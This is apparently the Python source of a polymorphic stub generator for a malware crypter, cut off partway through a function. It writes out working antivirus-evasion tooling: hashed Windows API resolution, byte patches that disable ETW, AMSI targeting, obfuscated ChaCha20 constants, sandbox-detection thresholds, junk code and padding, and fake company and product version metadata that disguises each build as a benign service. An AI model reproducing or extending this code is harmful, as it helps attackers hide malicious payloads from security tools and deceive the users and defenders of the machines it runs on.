#!/usr/bin/env python3
"""
generate_poly_stub.py - Polymorphic stub generator for per-build unique binaries.

Generates per build:
  1. stub_poly_hash.h        — Hash function (random algorithm) + 28 FH_* constants
  2. stub_poly_junk.c        — 40-80 random junk functions for code layout variation
  3. stub_poly_config.h      — Per-build config (magic, sections, charset, thresholds)
  4. stub_poly_metamorphic.h — Metamorphic function bodies
  5. stub_poly_iat.h         — IAT padding (12-20 benign API calls per build)
  6. stub_poly_padding.c/h   — Realistic .rdata padding (150-400KB per build)

Usage:
    python generate_poly_stub.py --outdir <directory>
"""

import argparse
import os
import random
import struct
import sys

# ---------------------------------------------------------------------------
# Hash algorithm implementations (must match C output exactly)
# ---------------------------------------------------------------------------

def djb2a_hash_narrow(s: str, seed: int) -> int:
    """DJB2a variant with custom seed, operating on ASCII bytes."""
    h = seed & 0xFFFFFFFF
    for c in s.encode('ascii'):
        h = (((h << 5) + h) ^ c) & 0xFFFFFFFF
    return h


def djb2a_hash_wide(s: str, seed: int) -> int:
    """DJB2a variant on raw UTF-16LE bytes with case folding (a-z -> A-Z)."""
    h = seed & 0xFFFFFFFF
    raw = s.encode('utf-16-le')
    for b in raw:
        c = b
        if 0x61 <= c <= 0x7A:
            c -= 0x20
        h = (((h << 5) + h) ^ c) & 0xFFFFFFFF
    return h


def fnv1a_hash_narrow(s: str) -> int:
    """FNV-1a 32-bit hash on ASCII bytes."""
    h = 0x811C9DC5
    for c in s.encode('ascii'):
        h = ((h ^ c) * 0x01000193) & 0xFFFFFFFF
    return h


def fnv1a_hash_wide(s: str) -> int:
    """FNV-1a 32-bit on raw UTF-16LE bytes with case folding."""
    h = 0x811C9DC5
    raw = s.encode('utf-16-le')
    for b in raw:
        c = b
        if 0x61 <= c <= 0x7A:
            c -= 0x20
        h = ((h ^ c) * 0x01000193) & 0xFFFFFFFF
    return h


def sdbm_hash_narrow(s: str, shift1: int, shift2: int) -> int:
    """SDBM hash variant with configurable shifts, on ASCII bytes."""
    h = 0
    for c in s.encode('ascii'):
        h = (c + (h << shift1) + (h << shift2) - h) & 0xFFFFFFFF
    return h


def sdbm_hash_wide(s: str, shift1: int, shift2: int) -> int:
    """SDBM variant on raw UTF-16LE bytes with case folding."""
    h = 0
    raw = s.encode('utf-16-le')
    for b in raw:
        c = b
        if 0x61 <= c <= 0x7A:
            c -= 0x20
        h = (c + (h << shift1) + (h << shift2) - h) & 0xFFFFFFFF
    return h


def rotating_xor_hash_narrow(s: str, shift1: int, shift2: int) -> int:
    """Rotating XOR hash with configurable shifts, on ASCII bytes."""
    h = 0
    for c in s.encode('ascii'):
        h = ((h << shift1) ^ (h >> shift2) ^ c) & 0xFFFFFFFF
    return h


def rotating_xor_hash_wide(s: str, shift1: int, shift2: int) -> int:
    """Rotating XOR on raw UTF-16LE bytes with case folding."""
    h = 0
    raw = s.encode('utf-16-le')
    for b in raw:
        c = b
        if 0x61 <= c <= 0x7A:
            c -= 0x20
        h = ((h << shift1) ^ (h >> shift2) ^ c) & 0xFFFFFFFF
    return h


def jenkins_hash_narrow(s: str) -> int:
    """Jenkins one-at-a-time hash on ASCII bytes."""
    h = 0
    for c in s.encode('ascii'):
        h = (h + c) & 0xFFFFFFFF
        h = (h + (h << 10)) & 0xFFFFFFFF
        h ^= (h >> 6)
    h = (h + (h << 3)) & 0xFFFFFFFF
    h ^= (h >> 11)
    h = (h + (h << 15)) & 0xFFFFFFFF
    return h


def jenkins_hash_wide(s: str) -> int:
    """Jenkins one-at-a-time on raw UTF-16LE bytes with case folding."""
    h = 0
    raw = s.encode('utf-16-le')
    for b in raw:
        c = b
        if 0x61 <= c <= 0x7A:
            c -= 0x20
        h = (h + c) & 0xFFFFFFFF
        h = (h + (h << 10)) & 0xFFFFFFFF
        h ^= (h >> 6)
    h = (h + (h << 3)) & 0xFFFFFFFF
    h ^= (h >> 11)
    h = (h + (h << 15)) & 0xFFFFFFFF
    return h


# ---------------------------------------------------------------------------
# Hash constant definitions (28 total)
# ---------------------------------------------------------------------------

# Wide hashes (module names — case-insensitive via byte-level folding)
WIDE_NAMES = [
    ("FH_KERNEL32", "KERNEL32.DLL"),
    ("FH_NTDLL",    "NTDLL.DLL"),
]

# Narrow hashes (function names — case-sensitive ASCII)
NARROW_NAMES = [
    ("FH_LoadLibraryA",             "LoadLibraryA"),
    ("FH_GetProcAddress",           "GetProcAddress"),
    ("FH_VirtualAlloc",             "VirtualAlloc"),
    ("FH_VirtualProtect",           "VirtualProtect"),
    ("FH_VirtualFree",              "VirtualFree"),
    ("FH_GetModuleHandleA",         "GetModuleHandleA"),
    ("FH_CreateFileA",              "CreateFileA"),
    ("FH_ReadFile",                 "ReadFile"),
    ("FH_GetFileSize",              "GetFileSize"),
    ("FH_CloseHandle",              "CloseHandle"),
    ("FH_GetSystemInfo",            "GetSystemInfo"),
    ("FH_GlobalMemoryStatusEx",     "GlobalMemoryStatusEx"),
    ("FH_GetDiskFreeSpaceExA",      "GetDiskFreeSpaceExA"),
    ("FH_Sleep",                    "Sleep"),
    ("FH_GetTickCount64",           "GetTickCount64"),
    ("FH_FindFirstFileA",           "FindFirstFileA"),
    ("FH_FindNextFileA",            "FindNextFileA"),
    ("FH_FindClose",                "FindClose"),
    ("FH_GetEnvironmentVariableA",  "GetEnvironmentVariableA"),
    ("FH_FlushInstructionCache",    "FlushInstructionCache"),
    ("FH_ExitProcess",              "ExitProcess"),
    ("FH_NtAllocateVirtualMemory",  "NtAllocateVirtualMemory"),
    ("FH_NtProtectVirtualMemory",   "NtProtectVirtualMemory"),
    ("FH_NtFreeVirtualMemory",      "NtFreeVirtualMemory"),
    ("FH_NtFlushInstructionCache",  "NtFlushInstructionCache"),
    ("FH_EtwEventWrite",            "EtwEventWrite"),
    ("FH_AmsiOpenSession",          "AmsiOpenSession"),
    ("FH_WriteFile",                "WriteFile"),
]


# ---------------------------------------------------------------------------
# Algorithm selection and C code generation
# ---------------------------------------------------------------------------

class HashAlgorithm:
    """Encapsulates a chosen hash algorithm with its parameters."""

    def __init__(self, name, narrow_fn, wide_fn, c_narrow, c_wide, params):
        self.name = name
        self.narrow_fn = narrow_fn
        self.wide_fn = wide_fn
        self.c_narrow = c_narrow      # C source for StubHash(const char*)
        self.c_wide = c_wide          # C source for StubHashW(const WCHAR*, USHORT)
        self.params = params


def make_djb2a():
    seed = random.randint(0x10000000, 0xFFFFFFFF)
    c_narrow = f"""static inline __attribute__((always_inline)) DWORD StubHash(const char *str) {{
    DWORD h = 0x{seed:08X}u;
    while (*str) {{
        h = ((h << 5) + h) ^ (unsigned char)*str++;
    }}
    return h;
}}"""
    c_wide = f"""static inline __attribute__((always_inline)) DWORD StubHashW(const WCHAR *str, USHORT lenBytes) {{
    DWORD h = 0x{seed:08X}u;
    const char *raw = (const char *)str;
    for (USHORT i = 0; i < lenBytes; i++) {{
        char c = raw[i];
        if (c >= 'a' && c <= 'z') c -= 0x20;
        h = ((h << 5) + h) ^ (unsigned char)c;
    }}
    return h;
}}"""
    return HashAlgorithm(
        name=f"DJB2a (seed 0x{seed:08X})",
        narrow_fn=lambda s: djb2a_hash_narrow(s, seed),
        wide_fn=lambda s: djb2a_hash_wide(s, seed),
        c_narrow=c_narrow,
        c_wide=c_wide,
        params={"seed": seed},
    )


def make_fnv1a():
    c_narrow = """static inline __attribute__((always_inline)) DWORD StubHash(const char *str) {
    DWORD h = 0x811C9DC5u;
    while (*str) {
        h = (h ^ (unsigned char)*str++) * 0x01000193u;
    }
    return h;
}"""
    c_wide = """static inline __attribute__((always_inline)) DWORD StubHashW(const WCHAR *str, USHORT lenBytes) {
    DWORD h = 0x811C9DC5u;
    const char *raw = (const char *)str;
    for (USHORT i = 0; i < lenBytes; i++) {
        char c = raw[i];
        if (c >= 'a' && c <= 'z') c -= 0x20;
        h = (h ^ (unsigned char)c) * 0x01000193u;
    }
    return h;
}"""
    return HashAlgorithm(
        name="FNV-1a",
        narrow_fn=fnv1a_hash_narrow,
        wide_fn=fnv1a_hash_wide,
        c_narrow=c_narrow,
        c_wide=c_wide,
        params={},
    )


def make_sdbm():
    shift1 = random.choice([6, 7, 8])
    shift2 = random.choice([14, 15, 16])
    c_narrow = f"""static inline __attribute__((always_inline)) DWORD StubHash(const char *str) {{
    DWORD h = 0;
    while (*str) {{
        h = (unsigned char)*str++ + (h << {shift1}) + (h << {shift2}) - h;
    }}
    return h;
}}"""
    c_wide = f"""static inline __attribute__((always_inline)) DWORD StubHashW(const WCHAR *str, USHORT lenBytes) {{
    DWORD h = 0;
    const char *raw = (const char *)str;
    for (USHORT i = 0; i < lenBytes; i++) {{
        char c = raw[i];
        if (c >= 'a' && c <= 'z') c -= 0x20;
        h = (unsigned char)c + (h << {shift1}) + (h << {shift2}) - h;
    }}
    return h;
}}"""
    return HashAlgorithm(
        name=f"SDBM (shifts {shift1},{shift2})",
        narrow_fn=lambda s: sdbm_hash_narrow(s, shift1, shift2),
        wide_fn=lambda s: sdbm_hash_wide(s, shift1, shift2),
        c_narrow=c_narrow,
        c_wide=c_wide,
        params={"shift1": shift1, "shift2": shift2},
    )


def make_rotating_xor():
    shift1 = random.choice([4, 5, 6, 7])
    shift2 = random.choice([24, 25, 27, 28])
    c_narrow = f"""static inline __attribute__((always_inline)) DWORD StubHash(const char *str) {{
    DWORD h = 0;
    while (*str) {{
        h = (h << {shift1}) ^ (h >> {shift2}) ^ (unsigned char)*str++;
    }}
    return h;
}}"""
    c_wide = f"""static inline __attribute__((always_inline)) DWORD StubHashW(const WCHAR *str, USHORT lenBytes) {{
    DWORD h = 0;
    const char *raw = (const char *)str;
    for (USHORT i = 0; i < lenBytes; i++) {{
        char c = raw[i];
        if (c >= 'a' && c <= 'z') c -= 0x20;
        h = (h << {shift1}) ^ (h >> {shift2}) ^ (unsigned char)c;
    }}
    return h;
}}"""
    return HashAlgorithm(
        name=f"Rotating-XOR (shifts {shift1},{shift2})",
        narrow_fn=lambda s: rotating_xor_hash_narrow(s, shift1, shift2),
        wide_fn=lambda s: rotating_xor_hash_wide(s, shift1, shift2),
        c_narrow=c_narrow,
        c_wide=c_wide,
        params={"shift1": shift1, "shift2": shift2},
    )


def make_jenkins():
    c_narrow = """static inline __attribute__((always_inline)) DWORD StubHash(const char *str) {
    DWORD h = 0;
    while (*str) {
        h += (unsigned char)*str++;
        h += h << 10;
        h ^= h >> 6;
    }
    h += h << 3;
    h ^= h >> 11;
    h += h << 15;
    return h;
}"""
    c_wide = """static inline __attribute__((always_inline)) DWORD StubHashW(const WCHAR *str, USHORT lenBytes) {
    DWORD h = 0;
    const char *raw = (const char *)str;
    for (USHORT i = 0; i < lenBytes; i++) {
        char c = raw[i];
        if (c >= 'a' && c <= 'z') c -= 0x20;
        h += (unsigned char)c;
        h += h << 10;
        h ^= h >> 6;
    }
    h += h << 3;
    h ^= h >> 11;
    h += h << 15;
    return h;
}"""
    return HashAlgorithm(
        name="Jenkins",
        narrow_fn=jenkins_hash_narrow,
        wide_fn=jenkins_hash_wide,
        c_narrow=c_narrow,
        c_wide=c_wide,
        params={},
    )


# ---------------------------------------------------------------------------
# VERSIONINFO randomization pools
# ---------------------------------------------------------------------------

VERSIONINFO_IDENTITIES = [
    ("AppHelper",      "Application Helper Service",          "AppHelper.exe",      "Contoso Ltd."),
    ("UpdateAgent",    "Automatic Update Agent",              "UpdateAgent.exe",    "Fabrikam Inc."),
    ("SyncService",    "Data Synchronization Service",        "SyncService.exe",    "Woodgrove Systems"),
    ("NetMonitor",     "Network Monitor Utility",             "NetMonitor.exe",     "Northwind Software"),
    ("CacheManager",   "Cache Management Service",            "CacheManager.exe",   "Litware Inc."),
    ("PerfOptimizer",  "Performance Optimization Tool",       "PerfOptimizer.exe",  "Proseware Inc."),
    ("TaskScheduler",  "Scheduled Task Runner",               "TaskRunner.exe",     "Adatum Corporation"),
    ("IndexHelper",    "Index Maintenance Helper",            "IndexHelper.exe",    "Adventure Works"),
    ("DiagService",    "Diagnostic Collection Service",       "DiagService.exe",    "Trey Research"),
    ("EventLogger",    "Event Logging Service",               "EventLogger.exe",    "Consolidated Messenger"),
    ("StorageUtil",    "Storage Optimization Utility",        "StorageUtil.exe",    "Contoso Ltd."),
    ("HealthCheck",    "System Health Monitor",               "HealthCheck.exe",    "Fabrikam Inc."),
    ("ConfigHost",     "Configuration Host Process",          "ConfigHost.exe",     "Woodgrove Systems"),
    ("ServiceAgent",   "Background Service Agent",            "ServiceAgent.exe",   "Northwind Software"),
    ("NotifyService",  "Notification Delivery Service",       "NotifyService.exe",  "Litware Inc."),
]

WINDOWS_BUILDS = [
    (10, 0, 19041),   # Win10 2004
    (10, 0, 19042),   # Win10 20H2
    (10, 0, 19043),   # Win10 21H1
    (10, 0, 19044),   # Win10 21H2
    (10, 0, 19045),   # Win10 22H2
    (10, 0, 22621),   # Win11 22H2
    (10, 0, 22631),   # Win11 23H2
    (10, 0, 26100),   # Win11 24H2
]


def generate_versioninfo(outdir, tools_dir):
    """Generate stub_versioninfo.rc + stub_manifest.manifest with randomized identity."""
    internal, description, original_filename, company = random.choice(VERSIONINFO_IDENTITIES)
    major, minor, build = random.choice(WINDOWS_BUILDS)
    patch = random.randint(1, 3999)

    ver_str = f"{major}.{minor}.{build}.{patch}"
    ver_csv = f"{major},{minor},{build},{patch}"

    # Generate RC file
    rc_lines = [
        '#include <winver.h>',
        '',
        '// Icon',
        '1 ICON "zerin_stub.ico"',
        '',
        '// Version Info',
        'VS_VERSION_INFO VERSIONINFO',
        f'FILEVERSION    {ver_csv}',
        f'PRODUCTVERSION {ver_csv}',
        'FILEFLAGSMASK  VS_FFI_FILEFLAGSMASK',
        'FILEFLAGS      0',
        'FILEOS         VOS_NT_WINDOWS32',
        'FILETYPE       VFT_APP',
        'BEGIN',
        '    BLOCK "StringFileInfo"',
        '    BEGIN',
        '        BLOCK "040904B0"',
        '        BEGIN',
        f'            VALUE "CompanyName",      "{company}"',
        f'            VALUE "FileDescription",  "{description}"',
        f'            VALUE "FileVersion",      "{ver_str}"',
        f'            VALUE "InternalName",     "{internal}"',
        f'            VALUE "LegalCopyright",   "Copyright (C) {random.choice([2022, 2023, 2024, 2025])} {company}. All rights reserved."',
        f'            VALUE "OriginalFilename", "{original_filename}"',
        f'            VALUE "ProductName",      "{description}"',
        f'            VALUE "ProductVersion",   "{ver_str}"',
        '        END',
        '    END',
        '    BLOCK "VarFileInfo"',
        '    BEGIN',
        '        VALUE "Translation", 0x0409, 1200',
        '    END',
        'END',
        '',
        '// Manifest',
        '1 24 "stub_manifest.manifest"',
        '',
    ]

    rc_path = os.path.join(outdir, "stub_versioninfo.rc")
    with open(rc_path, "w", newline="\n") as f:
        f.write("\n".join(rc_lines))

    # Generate manifest file
    manifest_lines = [
        '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>',
        '<assembly xmlns="urn:schemas-microsoft-com:asm.v1" manifestVersion="1.0">',
        f'  <assemblyIdentity type="win32" name="{company.split()[0]}.{internal}"',
        f'    version="{ver_str}" processorArchitecture="amd64"/>',
        '  <trustInfo xmlns="urn:schemas-microsoft-com:asm.v3">',
        '    <security>',
        '      <requestedPrivileges>',
        '        <requestedExecutionLevel level="asInvoker" uiAccess="false"/>',
        '      </requestedPrivileges>',
        '    </security>',
        '  </trustInfo>',
        '  <compatibility xmlns="urn:schemas-microsoft-com:compatibility.v1">',
        '    <application>',
        '      <supportedOS Id="{e2011457-1546-43c5-a5fe-008deee3d3f0}"/>',
        '      <supportedOS Id="{35138b9a-5d96-4fbd-8e2d-a2440225f93a}"/>',
        '      <supportedOS Id="{4a2f28e3-53b9-4441-ba9c-d69d4a4a6e38}"/>',
        '      <supportedOS Id="{1f676c76-80e1-4239-95bb-83d0f6d0da78}"/>',
        '      <supportedOS Id="{8e0f7a12-bfb3-4fe8-b9a5-48fd50a15a9a}"/>',
        '    </application>',
        '  </compatibility>',
        '</assembly>',
        '',
    ]

    manifest_path = os.path.join(outdir, "stub_manifest.manifest")
    with open(manifest_path, "w", newline="\n") as f:
        f.write("\n".join(manifest_lines))

    # Copy icon from tools directory if it exists
    import shutil
    icon_src = os.path.join(tools_dir, "zerin_stub.ico")
    icon_dst = os.path.join(outdir, "zerin_stub.ico")
    if os.path.isfile(icon_src) and not os.path.isfile(icon_dst):
        shutil.copy2(icon_src, icon_dst)

    return internal, ver_str


ALGORITHM_FACTORIES = [make_djb2a, make_fnv1a, make_sdbm, make_rotating_xor, make_jenkins]


def pick_algorithm() -> HashAlgorithm:
    factory = random.choice(ALGORITHM_FACTORIES)
    return factory()


def compute_constants(algo: HashAlgorithm, max_retries: int = 50) -> dict:
    """Compute all 28 FH_* constants with collision detection + retry."""
    for attempt in range(max_retries):
        values = {}
        collision = False

        for define_name, api_name in WIDE_NAMES:
            values[define_name] = algo.wide_fn(api_name)

        for define_name, api_name in NARROW_NAMES:
            values[define_name] = algo.narrow_fn(api_name)

        # Check for collisions
        seen = {}
        for name, val in values.items():
            if val in seen:
                collision = True
                break
            seen[val] = name

        if not collision:
            return values

        # Retry with a fresh algorithm instance (new random params)
        algo = pick_algorithm()

    raise RuntimeError(f"Failed to find collision-free hash constants after {max_retries} attempts")


# ---------------------------------------------------------------------------
# stub_poly_hash.h generation
# ---------------------------------------------------------------------------

def generate_hash_header(algo: HashAlgorithm, constants: dict) -> str:
    lines = []
    lines.append("/* Auto-generated by generate_poly_stub.py — DO NOT EDIT */")
    lines.append(f"/* Algorithm: {algo.name} */")
    lines.append("#ifndef STUB_POLY_HASH_H")
    lines.append("#define STUB_POLY_HASH_H")
    lines.append("")
    lines.append("#include <windows.h>")
    lines.append("")

    # Hash functions
    lines.append(algo.c_narrow)
    lines.append("")
    lines.append(algo.c_wide)
    lines.append("")

    # Constants
    lines.append("/* Pre-computed hash constants */")
    for define_name, _ in WIDE_NAMES:
        lines.append(f"#define {define_name:<36s} 0x{constants[define_name]:08X}u")

    lines.append("")
    for define_name, _ in NARROW_NAMES:
        lines.append(f"#define {define_name:<36s} 0x{constants[define_name]:08X}u")

    lines.append("")
    lines.append("#endif /* STUB_POLY_HASH_H */")
    lines.append("")
    return "\n".join(lines)


# ---------------------------------------------------------------------------
# stub_poly_junk.c generation
# ---------------------------------------------------------------------------

def random_hex_name() -> str:
    return f"poly_stub_fn_{random.randint(0, 0xFFFFFFFF):08x}"


def gen_arithmetic_chain(depth: int) -> list:
    """Generate an arithmetic computation chain."""
    lines = []
    lines.append("    unsigned int r = a;")
    for _ in range(depth):
        op = random.choice(["+", "^", "-", "*"])
        val = random.randint(1, 0xFFFF)
        lines.append(f"    r = (r {op} 0x{val:X}u);")
    lines.append("    return r;")
    return lines


def gen_bitwise_rotation(depth: int) -> list:
    """Generate bitwise rotation operations."""
    lines = []
    lines.append("    unsigned int r = a;")
    for _ in range(depth):
        shift = random.randint(1, 31)
        if random.random() < 0.5:
            lines.append(f"    r = (r << {shift}) | (r >> (32 - {shift}));")
        else:
            lines.append(f"    r = (r >> {shift}) | (r << (32 - {shift}));")
        val = random.randint(1, 0xFFFF)
        lines.append(f"    r ^= 0x{val:X}u;")
    lines.append("    return r;")
    return lines


def gen_array_computation() -> list:
    """Generate an array-based computation."""
    lines = []
    size = random.randint(4, 8)
    vals = [random.randint(0, 0xFF) for _ in range(size)]
    vals_str = ", ".join(f"0x{v:02X}" for v in vals)
    lines.append(f"    static const unsigned char tbl[] = {{ {vals_str} }};")
    lines.append(f"    unsigned int r = a;")
    lines.append(f"    for (int i = 0; i < {size}; i++) {{")
    lines.append(f"        r = (r * 31u) ^ tbl[i];")
    lines.append(f"    }}")
    lines.append(f"    return r;")
    return lines


def gen_short_loop() -> list:
    """Generate a short loop computation."""
    lines = []
    count = random.randint(3, 12)
    lines.append("    unsigned int r = a;")
    lines.append(f"    for (int i = 0; i < {count}; i++) {{")
    op = random.choice(["^=", "+=", "-="])
    shift = random.randint(1, 15)
    lines.append(f"        r {op} (r >> {shift}) + (unsigned int)i;")
    lines.append("    }")
    lines.append("    return r;")
    return lines


def generate_junk_functions(count: int) -> str:
    """Generate stub_poly_junk.c with `count` junk functions."""
    lines = []
    lines.append("/* Auto-generated by generate_poly_stub.py — DO NOT EDIT */")
    lines.append("#include <windows.h>")
    lines.append("")
    lines.append("volatile unsigned int g_poly_stub_state = 0;")
    lines.append("")

    func_names = []
    func_defs = []

    for i in range(count):
        name = random_hex_name()
        func_names.append(name)

        param_list = "unsigned int a"

        # Pick a body type (cross-function calls handled separately below)
        body_type = random.randint(0, 3)
        if body_type == 0:
            body_lines = gen_arithmetic_chain(random.randint(3, 8))
        elif body_type == 1:
            body_lines = gen_bitwise_rotation(random.randint(2, 5))
        elif body_type == 2:
            body_lines = gen_array_computation()
        else:
            body_lines = gen_short_loop()

        func_defs.append((name, param_list, body_lines))

    # Add cross-function call bodies for ~20% of functions (after first few are defined)
    for i in range(len(func_defs)):
        if i >= 3 and random.random() < 0.2:
            name, param_list, _ = func_defs[i]
            target_idx = random.randint(0, i - 1)
            target_name = func_names[target_idx]
            new_body = []
            new_body.append(f"    unsigned int r = {target_name}(a);")
            val = random.randint(1, 0xFFFF)
            new_body.append(f"    r ^= 0x{val:X}u;")
            new_body.append("    return r;")
            func_defs[i] = (name, param_list, new_body)

    # Emit forward declarations
    for name, param_list, _ in func_defs:
        lines.append(f"static unsigned int {name}({param_list});")
    lines.append("")

    # Emit function definitions
    for name, param_list, body_lines in func_defs:
        lines.append(f"static unsigned int {name}({param_list}) {{")
        lines.extend(body_lines)
        lines.append("}")
        lines.append("")

    # Emit poly_stub_init() that chains all functions
    lines.append("void poly_stub_init(void) {")
    lines.append("    unsigned int s = 0x{:08X}u;".format(random.randint(0, 0xFFFFFFFF)))
    for name in func_names:
        lines.append(f"    s = {name}(s);")
    lines.append("    g_poly_stub_state = s;")
    lines.append("}")
    lines.append("")

    return "\n".join(lines)


# ---------------------------------------------------------------------------
# Per-build config generation (shared between stub + crypter)
# ---------------------------------------------------------------------------

# Legitimate-looking PE section name pools (24 entries each)
CFG_SECTION_POOL = [".mrdata", ".voltbl", ".didat", ".00cfg", ".gxfg",
                    ".gehcont", ".retplne", ".idata", ".msvcjmc", ".gfids",
                    ".textbss", ".xcpt", ".minATL", ".tls", ".xdata",
                    ".edata", ".reloc", ".pdata", ".wixburn", ".cormeta",
                    ".gfguard", ".cfguard", ".retpol", ".mrfld"]
PAY_SECTION_POOL = [".rsrc1", ".shared", ".sxdata", ".rdata2",
                    ".data2", ".xdata1", ".tls1", ".orpc", ".rsrc2",
                    ".vladata", ".bss1", ".rodata", ".data3", ".rdata3",
                    ".xdata2", ".idata2", ".crt", ".drectve", ".data1",
                    ".npad", ".crthunk", ".rtc", ".tdata", ".prel"]


def _random_section_name():
    """Generate a random section name: '.' + 4-6 lowercase letters."""
    length = random.randint(4, 6)
    return "." + "".join(random.choice("abcdefghijklmnopqrstuvwxyz") for _ in range(length))

# Base English character frequency distribution (will be shuffled)
BASE_CHARSET_CHARS = (
    " " * 10 +
    "e" * 10 + "t" * 10 + "a" * 8 + "o" * 8 + "i" * 8 +
    "n" * 8 + "s" * 8 + "h" * 8 + "r" * 8 + "d" * 6 +
    "l" * 6 + "c" * 6 + "u" * 6 + "m" * 6 + "w" * 6 +
    "f" * 5 + "g" * 5 + "y" * 5 + "p" * 5 + "b" * 5 +
    "v" * 4 + "k" * 4 + "j" * 2 + "x" * 2 + "q" * 2 + "z" * 2 +
    "E" * 4 + "T" * 4 + "A" * 4 + "O" * 4 + "I" * 4 +
    "N" * 4 + "S" * 4 + "H" * 4 + "R" * 4 + "D" * 4 +
    "L" * 4 + "C" * 4 + "U" * 4 + "M" * 4 + "W" * 4 +
    "," * 3 + "." * 3 + ";" * 2 + ":" * 2 + "!" * 1 + "?" * 1 +
    "'" * 1 + '"' * 1 + "(" * 1 + ")" * 1 + " " * 2
)


def generate_shuffled_charset() -> str:
    """Generate a unique shuffled entropy charset per build."""
    chars = list(BASE_CHARSET_CHARS)
    random.shuffle(chars)
    return "".join(chars)


def generate_chacha_init_code() -> tuple:
    """Generate obfuscated ChaCha20 constant initialization.

    Instead of literal 0x61707865 etc., compute them via arithmetic
    from random intermediate values. Returns (code_lines, state_var_name).
    """
    # The four ChaCha20 constants (RFC 8439 "expand 32-byte k")
    constants = [0x61707865, 0x3320646e, 0x79622d32, 0x6b206574]
    lines = []
    for i, val in enumerate(constants):
        # Pick random addend/xor values that produce the constant
        method = random.randint(0, 2)
        if method == 0:
            # XOR method: a ^ b = val
            a = random.randint(0, 0xFFFFFFFF)
            b = a ^ val
            lines.append(f"    state[{i}] = 0x{a:08X}u ^ 0x{b:08X}u;")
        elif method == 1:
            # ADD method: a + b = val (mod 2^32)
            a = random.randint(0, 0xFFFFFFFF)
            b = (val - a) & 0xFFFFFFFF
            lines.append(f"    state[{i}] = 0x{a:08X}u + 0x{b:08X}u;")
        else:
            # SUB method: a - b = val (mod 2^32)
            b = random.randint(0, 0xFFFFFFFF)
            a = (val + b) & 0xFFFFFFFF
            lines.append(f"    state[{i}] = 0x{a:08X}u - 0x{b:08X}u;")
    return lines


def generate_etw_patch_code() -> tuple:
    """Generate a random multi-byte ETW patch sequence.

    Returns (patch_bytes_hex, patch_size) for a sequence that
    effectively makes the function return 0 (STATUS_SUCCESS).
    """
    # Various ways to make a function return 0 immediately
    patches = [
        # xor eax, eax; ret
        ([0x31, 0xC0, 0xC3], 3),
        # xor eax, eax; ret (alternate encoding)
        ([0x33, 0xC0, 0xC3], 3),
        # push 0; pop rax; ret
        ([0x6A, 0x00, 0x58, 0xC3], 4),
        # mov eax, 0; ret
        ([0xB8, 0x00, 0x00, 0x00, 0x00, 0xC3], 6),
        # xor eax, eax; nop; ret
        ([0x31, 0xC0, 0x90, 0xC3], 4),
        # sub eax, eax; ret
        ([0x29, 0xC0, 0xC3], 3),
    ]
    return random.choice(patches)


def generate_stub_config_header(magic, cfg_section, pay_section, charset,
                                 chacha_init_lines, etw_patch, etw_size,
                                 sb_min_cpu, sb_min_ram_gb, sb_min_disk_gb,
                                 sb_sleep_ms, sb_sleep_min_ms, sb_min_recent,
                                 lcg_mult, lcg_inc, lcg_shift) -> str:
    """Generate stub_poly_config.h shared by stub template and crypter."""
    # Escape charset for C string literal (handle special chars)
    escaped = ""
    for ch in charset:
        if ch == '"':
            escaped += '\\"'
        elif ch == '\\':
            escaped += '\\\\'
        elif ch == '\n':
            escaped += '\\n'
        elif ord(ch) < 32 or ord(ch) > 126:
            escaped += f'\\x{ord(ch):02x}'
        else:
            escaped += ch

    # Split charset into chunks for readable C array
    # Avoid splitting in the middle of escape sequences (e.g. \" or \\)
    chunk_size = 60
    charset_chunks = []
    pos = 0
    while pos < len(escaped):
        end = min(pos + chunk_size, len(escaped))
        # Don't split right after a backslash (it would escape the closing quote)
        while end < len(escaped) and end > pos and escaped[end - 1] == '\\':
            end -= 1
        if end == pos:  # degenerate case: chunk is all backslashes
            end = min(pos + chunk_size + 1, len(escaped))
        charset_chunks.append(f'    "{escaped[pos:end]}"')
        pos = end

    lines = []
    lines.append("/* Auto-generated by generate_poly_stub.py - DO NOT EDIT */")
    lines.append("#ifndef STUB_POLY_CONFIG_H")
    lines.append("#define STUB_POLY_CONFIG_H")
    lines.append("")
    lines.append(f"#define STUB_CONFIG_MAGIC      0x{magic:08X}u")
    lines.append(f'#define STUB_CFG_SECTION       "{cfg_section}"')
    lines.append(f'#define STUB_PAY_SECTION       "{pay_section}"')
    lines.append("")
    lines.append("/* Per-build shuffled entropy charset */")
    lines.append(f"#define STUB_ENTROPY_CHARSET_LEN {len(charset)}")
    lines.append("static const char STUB_ENTROPY_CHARSET[] =")
    lines.append("\n".join(charset_chunks) + ";")
    lines.append("")
    lines.append("/* ChaCha20 obfuscated state initialization */")
    lines.append("#define CHACHA_INIT_STATE(state) do { \\")
    for cl in chacha_init_lines:
        lines.append(f"{cl} \\")
    lines.append("} while(0)")
    lines.append("")
    lines.append("/* ETW multi-byte patch */")
    etw_bytes_str = ", ".join(f"0x{b:02X}" for b in etw_patch)
    lines.append(f"static const unsigned char STUB_ETW_PATCH[] = {{ {etw_bytes_str} }};")
    lines.append(f"#define STUB_ETW_PATCH_SIZE {etw_size}")
    lines.append("")
    lines.append("/* Randomized sandbox thresholds */")
    lines.append(f"#define SB_MIN_CPU          {sb_min_cpu}")
    lines.append(f"#define SB_MIN_RAM_GB       {sb_min_ram_gb}")
    lines.append(f"#define SB_MIN_DISK_GB      {sb_min_disk_gb}")
    lines.append(f"#define SB_SLEEP_MS         {sb_sleep_ms}")
    lines.append(f"#define SB_SLEEP_MIN_MS     {sb_sleep_min_ms}")
    lines.append(f"#define SB_MIN_RECENT       {sb_min_recent}")
    lines.append("")
    lines.append("/* Per-build LCG parameters for entropy pad generation */")
    lines.append(f"#define STUB_LCG_MULT   0x{lcg_mult:08X}u")
    lines.append(f"#define STUB_LCG_INC    0x{lcg_inc:04X}u")
    lines.append(f"#define STUB_LCG_SHIFT  {lcg_shift}")
    lines.append("")
    lines.append("#endif /* STUB_POLY_CONFIG_H */")
    lines.append("")
    return "\n".join(lines)


# ---------------------------------------------------------------------------
# Metamorphic transform generators
# ---------------------------------------------------------------------------

def gen_meta_entropy_pad(lcg_mult, lcg_inc, lcg_shift):
    """Generate metamorphic generate_entropy_pad with per-build LCG params.

    Also randomly selects loop unrolling factor (1x, 2x, or 4x).
    """
    unroll = random.choice([1, 2, 4])

    lines = []
    lines.append("static void generate_entropy_pad(uint32_t seed, uint8_t *pad, uint32_t pad_size) {")
    lines.append("    uint32_t state = seed;")
    lines.append("    uint32_t charset_len = STUB_ENTROPY_CHARSET_LEN;")

    if unroll == 1:
        lines.append("    for (uint32_t i = 0; i < pad_size; i++) {")
